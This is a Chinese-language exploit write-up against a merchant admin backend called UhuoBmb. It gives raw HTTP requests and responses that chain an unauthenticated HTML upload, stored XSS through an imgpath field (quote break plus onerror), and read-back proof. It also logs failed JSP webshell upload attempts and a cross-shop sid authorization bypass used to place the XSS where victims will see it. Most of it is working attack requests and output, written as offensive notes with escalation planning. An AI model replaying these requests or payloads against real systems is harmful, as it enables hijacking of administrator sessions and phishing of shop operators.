## 组件与注入点（源码依据）
UhuoBmb 商户后台 /UhuoBmb/bmb_cuxiao.jsp（200 / 约 18KB）：

```js
// L373-374  上传入口写死为此组件
url:'/Uploader/doUpload.jsp?imageType=poster&sid='+shopSid

// L314  海报列表渲染：imgpath 直接字符串拼接进 src 单引号属性
"<p style='text-align:center'><img "+classStyle+"src='"+data[i].imgpath+"' alt='' style='width:302px;height:191px'></p>"
$("#tbCuxiao").append(button)
```

服务端 CuxiaoManager.saveCuxiao 对 imgpath 不做任何过滤/转义，单引号 + onerror 原样入库。

## 复现请求（原样）

### 1) 免鉴权上传脚本载体（无 Cookie）
```http
POST /Uploader/doUpload.jsp?imageType=poster&sid=10145 HTTP/1.1
Host: upload.<parent>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="mall.html"
Content-Type: text/html

<html><body><h2>poster test</h2><script>document.title='XSS-OK'</script></body></html>
--X--
```
```http
HTTP/1.1 200
{"filename":"https://img.<parent>/imglib/45/01/01/00/poster/27601b59-d31b-4473-8564-375f84609a2f.html","imgname":"mall","imageType":"html"}
```

### 2) CDN 原样回源（载体可执行）
```http
GET /imglib/45/01/01/00/poster/27601b59-d31b-4473-8564-375f84609a2f.html HTTP/2
Host: img.<parent>
```
```http
HTTP/2 200
content-type: text/html
content-length: 165
x-oss-object-type: Normal

<html><body><h2>poster test</h2><script>document.title='XSS-OK'</script></body></html>
```
（body md5 9e99a1c0f0fd7bf4f92b1b9c23fb2919 == 源文件）

### 3) 写入 imgpath（需后台会话）
```http
POST /UhuoBmb/Manager HTTP/1.1
Host: <shop>:8080
Cookie: JSESSIONID=<REDACTED>
Content-Type: application/json;charset=UTF-8
X-Requested-With: XMLHttpRequest

{"para":{"sid":"10145","title":"POSTER-EXEC-PROOF","content":"x","imgpath":"https://img.<parent>/imglib/45/01/01/00/poster/27601b59-d31b-4473-8564-375f84609a2f.html' onerror='window.__p=1"},"beanName":"CuxiaoManager","method":"saveCuxiao"}
```
```json
{"Status":true,"Msg":"success","Data":null}
```

### 4) 回读确认原样落库
```http
POST /UhuoBmb/Manager HTTP/1.1
Host: <shop>:8080
Cookie: JSESSIONID=<REDACTED>
Content-Type: application/json;charset=UTF-8
X-Requested-With: XMLHttpRequest

{"para":{"sid":"10145"},"beanName":"CuxiaoManager","method":"getCuxiaoList"}
```
```json
{"Status":true,"Msg":"success","Data":"[{\"pid\":2,\"sid\":10145,\"title\":\"POSTER-EXEC-PROOF\",\"imgpath\":\"https://img.<parent>/imglib/45/01/01/00/poster/27601b59-d31b-4473-8564-375f84609a2f.html' onerror='window.__p=1\",\"content\":\"x\"}]"}
```

页面最终渲染：
```html
<img src='https://img.<parent>/imglib/.../27601b59-....html' onerror='window.__p=1' alt=''>
```
单引号闭合 src，onerror 在管理员浏览器上下文执行 —— 判据：控制台 `window.__p === 1`。

## 上限阴性（实测证否，勿再走）
```http
POST /Uploader/doUpload.jsp?imageType=poster&sid=10145 HTTP/1.1
Host: upload.<parent>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="p1.jsp"
Content-Type: image/jpeg

<%= 7*7 %>
--X--
```
- 返回 `https://img.<parent>/imglib/.../d0a41532-....jsp`；GET → `200 application/octet-stream` 原文 `<%= 7*7 %>`（不解析）
- GET `http://<shop>:8080/imglib/.../d0a41532-....jsp` → `404 JSP file not found`（Tomcat 8.5.69）；另一节点 IIS 同路径 404
- poster/logo/dishes/hygienic 四个 imageType 均落 .jsp 均不解析
- filename 不可控：`Uploader/x1.jsp`、`u/x1.html` 都被重写为 `imglib/<mid>/01/01/00/<type>/<uuid>.<ext>`
- `changeSize.jsp` → `{"status":"error"}`；`doUploadDish.jsp` → 强制 imageType=png
- 后台 bmb_user / bmb_role / bmb_dish / bmb_area 均 404，无文件管理/模板/调度/DB 控制台类功能
结论：只能做后台存储型 XSS / 钓鱼闭环，无法升级 webshell 或 RCE。

## 配套越权（放大面）
saveCuxiao 只信请求体 sid，不校验是否为当前会话店铺 → 任意本商户会话可写其他店铺促销（sid 水平越权），让 XSS 落在受害者常看的店铺上。详见 uhuobmb-cuxiao-savecuxiao-cross-shop-write。